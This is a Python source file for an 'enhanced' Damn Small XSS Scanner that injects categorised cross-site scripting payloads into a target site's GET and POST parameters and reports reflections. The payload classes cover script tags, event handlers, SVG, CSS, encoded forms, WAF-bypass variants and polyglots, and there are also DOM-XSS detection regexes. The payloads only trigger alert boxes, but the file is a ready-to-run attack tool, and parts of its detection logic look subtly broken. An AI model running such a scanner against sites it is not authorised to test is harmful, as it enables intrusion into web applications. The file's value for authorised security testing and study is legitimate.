#!/usr/bin/python3
"""
Improved DSXS (Damn Small XSS Scanner)
Enhanced version with diverse XSS payloads and improved code structure
"""

import optparse
import random
import re
import string
import urllib
import urllib.parse
import urllib.request
import json
import base64
import html
from typing import List, Dict, Tuple, Optional, Any
from dataclasses import dataclass
from enum import Enum

# Version information
NAME = "Damn Small XSS Scanner (DSXS) Enhanced"
VERSION = "1.0.0"
AUTHOR = "Enhanced by AI Assistant"
LICENSE = "Public domain (FREE)"

# Constants
TIMEOUT = 30
PREFIX_SUFFIX_LENGTH = 5
GET, POST = "GET", "POST"
COOKIE, UA, REFERER = "Cookie", "User-Agent", "Referer"

# Character pools for different filtering levels
SMALLER_CHAR_POOL = ('<', '>')
LARGER_CHAR_POOL = ('\'', '"', '>', '<', ';')
EXTENDED_CHAR_POOL = ('\'', '"', '>', '<', ';', '(', ')', '{', '}', '[', ']', '=', '+', '-', '*', '/', '%', '&', '|', '^', '~', '`')

# DOM filter regex
DOM_FILTER_REGEX = r"(?s)<!--.*?-->|\bescape\([^)]+\)|\([^)]+==[^(]+\)|\"[^\"]+\"|'[^']+'"

class PayloadCategory(Enum):
    """XSS payload categories"""
    BASIC = "basic"
    ENCODED = "encoded"
    EVENT_HANDLERS = "event_handlers"
    SVG = "svg"
    CSS = "css"
    JAVASCRIPT = "javascript"
    HTML5 = "html5"
    WAF_BYPASS = "waf_bypass"
    POLYGLOT = "polyglot"

@dataclass
class XSSPayload:
    """XSS payload data structure"""
    payload: str
    category: PayloadCategory
    description: str
    context: str
    encoding: Optional[str] = None
    bypass_technique: Optional[str] = None

@dataclass
class ScanResult:
    """XSS scan result data structure"""
    parameter: str
    method: str
    payload: str
    context: str
    filtering: str
    confidence: str
    category: PayloadCategory

class XSSPayloadGenerator:
    """Enhanced XSS payload generator with diverse payloads"""
    
    def __init__(self):
        self.payloads = self._initialize_payloads()
    
    def _initialize_payloads(self) -> Dict[PayloadCategory, List[XSSPayload]]:
        """Initialize all XSS payloads by category"""
        payloads = {}
        
        # Basic payloads
        payloads[PayloadCategory.BASIC] = [
            XSSPayload("<script>alert('XSS')</script>", PayloadCategory.BASIC, "Basic script tag", "script"),
            XSSPayload("<img src=x onerror=alert('XSS')>", PayloadCategory.BASIC, "Image with onerror", "img"),
            XSSPayload("<svg onload=alert('XSS')>", PayloadCategory.BASIC, "SVG with onload", "svg"),
            XSSPayload("javascript:alert('XSS')", PayloadCategory.BASIC, "JavaScript protocol", "url"),
            XSSPayload("<iframe src=javascript:alert('XSS')>", PayloadCategory.BASIC, "Iframe with javascript", "iframe"),
        ]
        
        # Encoded payloads
        payloads[PayloadCategory.ENCODED] = [
            XSSPayload("&lt;script&gt;alert('XSS')&lt;/script&gt;", PayloadCategory.ENCODED, "HTML encoded", "html_encoded"),
            XSSPayload("%3Cscript%3Ealert('XSS')%3C/script%3E", PayloadCategory.ENCODED, "URL encoded", "url_encoded"),
            XSSPayload("\\x3Cscript\\x3Ealert('XSS')\\x3C/script\\x3E", PayloadCategory.ENCODED, "Hex encoded", "hex_encoded"),
            XSSPayload("\\u003Cscript\\u003Ealert('XSS')\\u003C/script\\u003E", PayloadCategory.ENCODED, "Unicode encoded", "unicode_encoded"),
            XSSPayload(base64.b64encode(b"<script>alert('XSS')</script>").decode(), PayloadCategory.ENCODED, "Base64 encoded", "base64_encoded"),
        ]
        
        # Event handler payloads
        payloads[PayloadCategory.EVENT_HANDLERS] = [
            XSSPayload("<img src=x onerror=alert('XSS')>", PayloadCategory.EVENT_HANDLERS, "onerror event", "img"),
            XSSPayload("<body onload=alert('XSS')>", PayloadCategory.EVENT_HANDLERS, "onload event", "body"),
            XSSPayload("<input onfocus=alert('XSS') autofocus>", PayloadCategory.EVENT_HANDLERS, "onfocus event", "input"),
            XSSPayload("<select onfocus=alert('XSS') autofocus>", PayloadCategory.EVENT_HANDLERS, "onfocus event", "select"),
            XSSPayload("<textarea onfocus=alert('XSS') autofocus>", PayloadCategory.EVENT_HANDLERS, "onfocus event", "textarea"),
            XSSPayload("<keygen onfocus=alert('XSS') autofocus>", PayloadCategory.EVENT_HANDLERS, "onfocus event", "keygen"),
            XSSPayload("<video onloadstart=alert('XSS')>", PayloadCategory.EVENT_HANDLERS, "onloadstart event", "video"),
            XSSPayload("<audio onloadstart=alert('XSS')>", PayloadCategory.EVENT_HANDLERS, "onloadstart event", "audio"),
            XSSPayload("<details open ontoggle=alert('XSS')>", PayloadCategory.EVENT_HANDLERS, "ontoggle event", "details"),
        ]
        
        # SVG payloads
        payloads[PayloadCategory.SVG] = [
            XSSPayload("<svg onload=alert('XSS')>", PayloadCategory.SVG, "SVG onload", "svg"),
            XSSPayload("<svg><script>alert('XSS')</script></svg>", PayloadCategory.SVG, "SVG with script", "svg"),
            XSSPayload("<svg><foreignObject><script>alert('XSS')</script></foreignObject></svg>", PayloadCategory.SVG, "SVG foreignObject", "svg"),
            XSSPayload("<svg><animate onbegin=alert('XSS')>", PayloadCategory.SVG, "SVG animate", "svg"),
            XSSPayload("<svg><set onbegin=alert('XSS')>", PayloadCategory.SVG, "SVG set", "svg"),
        ]
        
        # CSS payloads
        payloads[PayloadCategory.CSS] = [
            XSSPayload("<style>@import'javascript:alert(\"XSS\")';</style>", PayloadCategory.CSS, "CSS import", "style"),
            XSSPayload("<link rel=stylesheet href=javascript:alert('XSS')>", PayloadCategory.CSS, "Link stylesheet", "link"),
            XSSPayload("<style>body{background:url('javascript:alert(\"XSS\")')}</style>", PayloadCategory.CSS, "CSS background", "style"),
        ]
        
        # JavaScript payloads
        payloads[PayloadCategory.JAVASCRIPT] = [
            XSSPayload("<script>eval(String.fromCharCode(97,108,101,114,116,40,39,88,83,83,39,41))</script>", PayloadCategory.JAVASCRIPT, "String.fromCharCode", "script"),
            XSSPayload("<script>Function('alert(\"XSS\")')()</script>", PayloadCategory.JAVASCRIPT, "Function constructor", "script"),
            XSSPayload("<script>setTimeout('alert(\"XSS\")',0)</script>", PayloadCategory.JAVASCRIPT, "setTimeout", "script"),
            XSSPayload("<script>setInterval('alert(\"XSS\")',0)</script>", PayloadCategory.JAVASCRIPT, "setInterval", "script"),
            XSSPayload("<script>new Function('alert(\"XSS\")')()</script>", PayloadCategory.JAVASCRIPT, "new Function", "script"),
        ]
        
        # HTML5 payloads
        payloads[PayloadCategory.HTML5] = [
            XSSPayload("<video><source onerror=alert('XSS')>", PayloadCategory.HTML5, "Video source", "video"),
            XSSPayload("<audio><source onerror=alert('XSS')>", PayloadCategory.HTML5, "Audio source", "audio"),
            XSSPayload("<form><button formaction=javascript:alert('XSS')>", PayloadCategory.HTML5, "Form action", "form"),
            XSSPayload("<input oninput=alert('XSS')>", PayloadCategory.HTML5, "Input event", "input"),
        ]
        
        # WAF bypass payloads
        payloads[PayloadCategory.WAF_BYPASS] = [
            XSSPayload("<ScRiPt>alert('XSS')</ScRiPt>", PayloadCategory.WAF_BYPASS, "Case variation", "script"),
            XSSPayload("<script>alert(String.fromCharCode(88,83,83))</script>", PayloadCategory.WAF_BYPASS, "String encoding", "script"),
            XSSPayload("<script>alert(/XSS/.source)</script>", PayloadCategory.WAF_BYPASS, "Regex source", "script"),
            XSSPayload("<script>alert('XSS'.replace(/X/g,'X'))</script>", PayloadCategory.WAF_BYPASS, "String replace", "script"),
            XSSPayload("<script>alert('XSS'.split('').join(''))</script>", PayloadCategory.WAF_BYPASS, "String split/join", "script"),
            XSSPayload("<script>alert('XSS'.substr(0,3))</script>", PayloadCategory.WAF_BYPASS, "String substr", "script"),
            XSSPayload("<script>alert('XSS'.slice(0,3))</script>", PayloadCategory.WAF_BYPASS, "String slice", "script"),
            XSSPayload("<script>alert('XSS'.charAt(0)+'XSS'.charAt(1)+'XSS'.charAt(2))</script>", PayloadCategory.WAF_BYPASS, "String charAt", "script"),
        ]
        
        # Polyglot payloads
        payloads[PayloadCategory.POLYGLOT] = [
            XSSPayload("javascript:/*-/*`/*\\`/*'/*\"/**/(/* */oNcLiCk=alert() )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\\x3csVg/<sVg/oNloAd=alert()//>", PayloadCategory.POLYGLOT, "Complex polyglot", "polyglot"),
            XSSPayload("jaVasCript:/*-/*`/*\\`/*'/*\"/**/(/* */oNcLiCk=alert() )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\\x3csVg/<sVg/oNloAd=alert()//>", PayloadCategory.POLYGLOT, "JavaScript polyglot", "polyglot"),
        ]
        
        return payloads
    
    def get_payloads_by_category(self, category: PayloadCategory) -> List[XSSPayload]:
        """Get payloads by category"""
        return self.payloads.get(category, [])
    
    def get_all_payloads(self) -> List[XSSPayload]:
        """Get all payloads"""
        all_payloads = []
        for category_payloads in self.payloads.values():
            all_payloads.extend(category_payloads)
        return all_payloads
    
    def get_random_payloads(self, count: int = 10) -> List[XSSPayload]:
        """Get random payloads from all categories"""
        all_payloads = self.get_all_payloads()
        return random.sample(all_payloads, min(count, len(all_payloads)))

class XSSScanner:
    """Enhanced XSS scanner with improved structure"""
    
    def __init__(self, proxy=None, cookie=None, ua=None, referer=None):
        self.headers = {}
        self.proxy = proxy
        self.payload_generator = XSSPayloadGenerator()
        self.results = []
        
        # Initialize headers
        self.headers = dict(filter(lambda _: _[1], (
            (COOKIE, cookie), 
            (UA, ua or NAME), 
            (REFERER, referer)
        )))
        
        # Setup proxy if provided
        if proxy:
            urllib.request.install_opener(
                urllib.request.build_opener(
                    urllib.request.ProxyHandler({'http': proxy})
                )
            )
    
    def _retrieve_content(self, url: str, data: Optional[str] = None) -> str:
        """Retrieve content from URL"""
        try:
            # URL encode spaces after query parameters
            processed_url = "".join(
                url[i].replace(' ', "%20") if i > url.find('?') else url[i] 
                for i in range(len(url))
            )
            
            req = urllib.request.Request(
                processed_url, 
                data.encode("utf8", "ignore") if data else None, 
                self.headers
            )
            response = urllib.request.urlopen(req, timeout=TIMEOUT)
            content = response.read()
            
            return content.decode("utf8", "ignore") if hasattr(content, "decode") else ""
            
        except Exception as ex:
            error_content = ex.read() if hasattr(ex, "read") else str(ex.args[-1])
            return error_content.decode("utf8", "ignore") if hasattr(error_content, "decode") else ""
    
    def _contains_chars(self, content: str, chars: Tuple[str, ...]) -> bool:
        """Check if content contains all required characters"""
        if not chars:
            return True
        
        # Remove escaped characters
        content = re.sub(r"\\[%s]" % re.escape("".join(chars)), "", content)
        return all(char in content for char in chars)
    
    def _detect_dom_xss(self, content: str) -> Optional[str]:
        """Detect DOM-based XSS vulnerabilities"""
        dom_patterns = [
            r"(?s)<script[^>]*>[^<]*?(var|\n)\s*(\w+)\s*=[^;]*(document\.(location|URL|documentURI)|location\.(href|search)|window\.location)[^;]*;[^<]*(document\.write(ln)?\(|\.innerHTML\s*=|eval\(|setTimeout\(|setInterval\(|location\.(replace|assign)\(|setAttribute\()[^;]*\2.*?</script>",
            r"(?s)<script[^>]*>[^<]*(document\.write\(|\.innerHTML\s*=|eval\(|setTimeout\(|setInterval\(|location\.(replace|assign)\(|setAttribute\()[^;]*(document\.(location|URL|documentURI)|location\.(href|search)|window\.location).*?</script>",
        ]
        
        for pattern in dom_patterns:
            match = re.search(pattern, content)
            if match:
                return match.group(0)
        return None
    
    def _test_payload(self, url: str, data: Optional[str], parameter: str, 
                     method: str, payload: XSSPayload) -> Optional[ScanResult]:
        """Test a specific payload against a parameter"""
        try:
            # Generate tampered URL/data
            if method == GET:
                tampered_url = self._inject_payload_to_url(url, parameter, payload.payload)
                content = self._retrieve_content(tampered_url, data)
            else:
                tampered_data = self._inject_payload_to_data(data, parameter, payload.payload)
                content = self._retrieve_content(url, tampered_data)
            
            # Check for XSS patterns
            result = self._analyze_response(content, payload, parameter, method)
            return result
            
        except Exception as ex:
            print(f" (x) Error testing payload: {ex}")
            return None
    
    def _inject_payload_to_url(self, url: str, parameter: str, payload: str) -> str:
        """Inject payload into URL parameter"""
        # Add random prefix/suffix to payload
        prefix = "".join(random.sample(string.ascii_lowercase, PREFIX_SUFFIX_LENGTH))
        suffix = "".join(random.sample(string.ascii_lowercase, PREFIX_SUFFIX_LENGTH))
        full_payload = f"{prefix}{payload}{suffix}"
        
        # URL encode the payload
        encoded_payload = urllib.parse.quote(full_payload)
        
        # Replace parameter value
        pattern = r"((\A|[?&])(?P<param>[\w\[\]]+)=)(?P<value>[^&#]*)"
        def replace_param(match):
            if match.group("param") == parameter:
                return f"{match.group(1)}{encoded_payload}"
            return match.group(0)
        
        result = re.sub(pattern, replace_param, url)
        
        # Debug output
        print(f"  (d) Original URL: {url}")
        print(f"  (d) Injected URL: {result}")
        print(f"  (d) Payload: {full_payload}")
        
        return result
    
    def _inject_payload_to_data(self, data: str, parameter: str, payload: str) -> str:
        """Inject payload into POST data parameter"""
        # Add random prefix/suffix to payload
        prefix = "".join(random.sample(string.ascii_lowercase, PREFIX_SUFFIX_LENGTH))
        suffix = "".join(random.sample(string.ascii_lowercase, PREFIX_SUFFIX_LENGTH))
        full_payload = f"{prefix}{payload}{suffix}"
        
        # URL encode the payload
        encoded_payload = urllib.parse.quote(full_payload)
        
        # Replace parameter value
        pattern = r"((\A|[?&])(?P<param>[\w\[\]]+)=)(?P<value>[^&#]*)"
        def replace_param(match):
            if match.group("param") == parameter:
                return f"{match.group(1)}{encoded_payload}"
            return match.group(0)
        
        return re.sub(pattern, replace_param, data)
    
    def _analyze_response(self, content: str, payload: XSSPayload, 
                         parameter: str, method: str) -> Optional[ScanResult]:
        """Analyze response for XSS vulnerabilities"""
        # Debug: Print response content
        print(f"  (d) Response length: {len(content)}")
        print(f"  (d) Looking for payload: {payload.payload}")
        
        # Regular patterns for XSS detection
        regular_patterns = [
            (r"\A[^<>]*%(chars)s[^<>]*\Z", ('<', '>'), "pure text response", None),
            (r"<!--[^>]*%(chars)s|%(chars)s[^<]*-->", ('<', '>'), "inside comment", None),
            (r"(?s)<script[^>]*>[^<]*?'[^<']*%(chars)s|%(chars)s[^<']*'[^<]*</script>", ('\'', ';'), "inside <script> tags, single-quotes", r"\\'|{[^\n]+}"),
            (r'(?s)<script[^>]*>[^<]*?"[^<"]*%(chars)s|%(chars)s[^<"]*"[^<]*</script>', ('"', ';'), "inside <script> tags, double-quotes", r'\\"|{[^\n]+}'),
            (r"(?s)<script[^>]*>[^<]*?%(chars)s|%(chars)s[^<]*</script>", (';',), "inside <script> tags", r"&(#\d+|[a-z]+);|'[^'\s]+'|\"[^\"\s]+\"|{[^\n]+}"),
            (r">[^<]*%(chars)s[^<]*(<|\Z)", ('<', '>'), "outside of tags", r"(?s)<script.+?</script>|<!--.*?-->"),
            (r"<[^>]*=\s*'[^>']*%(chars)s[^>']*'[^>]*>", ('\'',), "inside tag, single-quotes", r"(?s)<script.+?</script>|<!--.*?-->|\\"),
            (r'<[^>]*=\s*"[^>"]*%(chars)s[^>"]*"[^>]*>', ('"',), "inside tag, double-quotes", r"(?s)<script.+?</script>|<!--.*?-->|\\"),
            (r"<[^>]*%(chars)s[^>]*>", (), "inside tag, outside quotes", r"(?s)<script.+?</script>|<!--.*?-->|=\s*'[^']*'|=\s*\"[^\"]*\""),
        ]
        
        # Simple check: look for the payload directly in the response
        if payload.payload in content:
            print(f"  (d) Found payload directly in response!")
            # Determine filtering level
            filtering = "no" if all(char in payload.payload for char in LARGER_CHAR_POOL) else "some"
            confidence = "high" if filtering == "no" else "medium"
            
            return ScanResult(
                parameter=parameter,
                method=method,
                payload=payload.payload,
                context="direct reflection",
                filtering=filtering,
                confidence=confidence,
                category=payload.category
            )
        
        # Add random prefix/suffix to payload for detection
        prefix = "".join(random.sample(string.ascii_lowercase, PREFIX_SUFFIX_LENGTH))
        suffix = "".join(random.sample(string.ascii_lowercase, PREFIX_SUFFIX_LENGTH))
        search_payload = f"{prefix}{payload.payload}{suffix}"
        
        for regex, condition, context, content_removal_regex in regular_patterns:
            filtered_content = re.sub(content_removal_regex or "", "", content)
            
            # Look for our payload in the response
            for match in re.finditer(f"{re.escape(prefix)}([^ ]+?){re.escape(suffix)}", filtered_content, re.I):
                found_payload = match.group(1)
                context_match = re.search(regex % {"chars": re.escape(found_payload)}, filtered_content, re.I)
                
                if context_match and found_payload.strip():
                    if self._contains_chars(found_payload, condition):
                        # Determine filtering level
                        filtering = "no" if all(char in found_payload for char in LARGER_CHAR_POOL) else "some"
                        confidence = "high" if filtering == "no" else "medium"
                        
                        return ScanResult(
                            parameter=parameter,
                            method=method,
                            payload=payload.payload,
                            context=context,
                            filtering=filtering,
                            confidence=confidence,
                            category=payload.category
                        )
        
        return None
    
    def scan_parameter(self, url: str, data: Optional[str], parameter: str, 
                      method: str, categories: List[PayloadCategory] = None) -> List[ScanResult]:
        """Scan a specific parameter with specified payload categories"""
        results = []
        
        if categories is None:
            categories = [PayloadCategory.BASIC, PayloadCategory.ENCODED, PayloadCategory.EVENT_HANDLERS]
        
        print(f"* scanning {method} parameter '{parameter}'")
        
        for category in categories:
            payloads = self.payload_generator.get_payloads_by_category(category)
            for payload in payloads:
                result = self._test_payload(url, data, parameter, method, payload)
                if result:
                    results.append(result)
                    print(f" (i) {method} parameter '{parameter}' appears to be XSS vulnerable ({result.context}, {result.filtering} filtering, {result.confidence} confidence)")
                    print(f"  (o) Payload: {payload.payload}")
                    print(f"  (o) Category: {payload.category.value}")
                    break  # Found vulnerability, move to next category
        
        return results
    
    def scan_page(self, url: str, data: Optional[str] = None, 
                  categories: List[PayloadCategory] = None) -> List[ScanResult]:
        """Scan a page for XSS vulnerabilities"""
        all_results = []
        
        # Normalize URL and data
        url = re.sub(r"=(&|\Z)", "=1\g<1>", url) if url else url
        data = re.sub(r"=(&|\Z)", "=1\g<1>", data) if data else data
        
        # Check for DOM XSS
        original_content = re.sub(DOM_FILTER_REGEX, "", self._retrieve_content(url, data))
        dom_xss = self._detect_dom_xss(original_content)
        if dom_xss:
            print(" (i) page itself appears to be XSS vulnerable (DOM)")
            print(f"  (o) ...{dom_xss[:100]}...")
        
        # Scan parameters
        try:
            for phase in (GET, POST):
                current = url if phase == GET else (data or "")
                parameters = re.findall(r"((\A|[?&])(?P<parameter>[\w\[\]]+)=)(?P<value>[^&#]*)", current)
                
                if not parameters:
                    if phase == GET and not data:
                        print(" (x) no usable GET/POST parameters found")
                    continue
                
                for match in parameters:
                    parameter = match[2]  # parameter name
                    results = self.scan_parameter(url, data, parameter, phase, categories)
                    all_results.extend(results)
        
        except KeyboardInterrupt:
            print("\r (x) Ctrl-C pressed")
        
        return all_results

def main():
    """Main function"""
    print(f"{NAME} #v{VERSION}\n by: {AUTHOR}\n")
    
    parser = optparse.OptionParser(version=VERSION)
    parser.add_option("-u", "--url", dest="url", help="Target URL (e.g. \"http://www.target.com/page.php?id=1\")")
    parser.add_option("--data", dest="data", help="POST data (e.g. \"query=test\")")
    parser.add_option("--cookie", dest="cookie", help="HTTP Cookie header value")
    parser.add_option("--user-agent", dest="ua", help="HTTP User-Agent header value")
    parser.add_option("--referer", dest="referer", help="HTTP Referer header value")
    parser.add_option("--proxy", dest="proxy", help="HTTP proxy address (e.g. \"http://127.0.0.1:8080\")")
    parser.add_option("--categories", dest="categories", help="Payload categories to use (comma-separated): basic,encoded,event_handlers,svg,css,javascript,html5,waf_bypass,polyglot")
    parser.add_option("--output", dest="output", help="Output file for results (JSON format)")
    
    options, _ = parser.parse_args()
    
    if not options.url:
        parser.print_help()
        return
    
    # Parse categories
    categories = []
    if options.categories:
        for cat in options.categories.split(','):
            try:
                categories.append(PayloadCategory(cat.strip()))
            except ValueError:
                print(f" (x) Unknown category: {cat}")
                return
    else:
        categories = [PayloadCategory.BASIC, PayloadCategory.ENCODED, PayloadCategory.EVENT_HANDLERS]
    
    # Initialize scanner
    scanner = XSSScanner(options.proxy, options.cookie, options.ua, options.referer)
    
    # Scan
    url = options.url if options.url.startswith("http") else f"http://{options.url}"
    results = scanner.scan_page(url, options.data, categories)
    
    # Output results
    print(f"\nscan results: {len(results)} vulnerabilities found")
    
    if options.output and results:
        output_data = []
        for result in results:
            output_data.append({
                "parameter": result.parameter,
                "method": result.method,
                "payload": result.payload,
                "context": result.context,
                "filtering": result.filtering,
                "confidence": result.confidence,
                "category": result.category.value
            })
        
        with open(options.output, 'w') as f:
            json.dump(output_data, f, indent=2)
        print(f"Results saved to: {options.output}")

if __name__ == "__main__":
    main()
